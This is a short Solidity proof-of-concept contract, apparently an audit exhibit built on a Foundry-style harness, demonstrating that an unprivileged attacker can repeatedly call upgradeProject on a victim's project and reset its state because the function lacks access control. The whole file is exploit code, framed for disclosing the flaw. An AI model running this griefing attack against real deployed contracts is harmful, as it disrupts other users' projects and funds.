// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(victim);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);

        // Round 1: unprivileged attacker resets victim's project state.
        bool ok1 = _bypass("upgradeProject_victimProject_round1", address(blueprint), data);
        assertTrue(ok1, "bypass failed round1");

        // Round 2: persistent attacker repeats the griefing.
        bool ok2 = _bypass("upgradeProject_victimProject_round2", address(blueprint), data);
        assertTrue(ok2, "bypass failed round2");

        // Direct attacker call also succeeds (no access control).
        vm.prank(attacker);
        blueprint.upgradeProject(pid);
    }
}
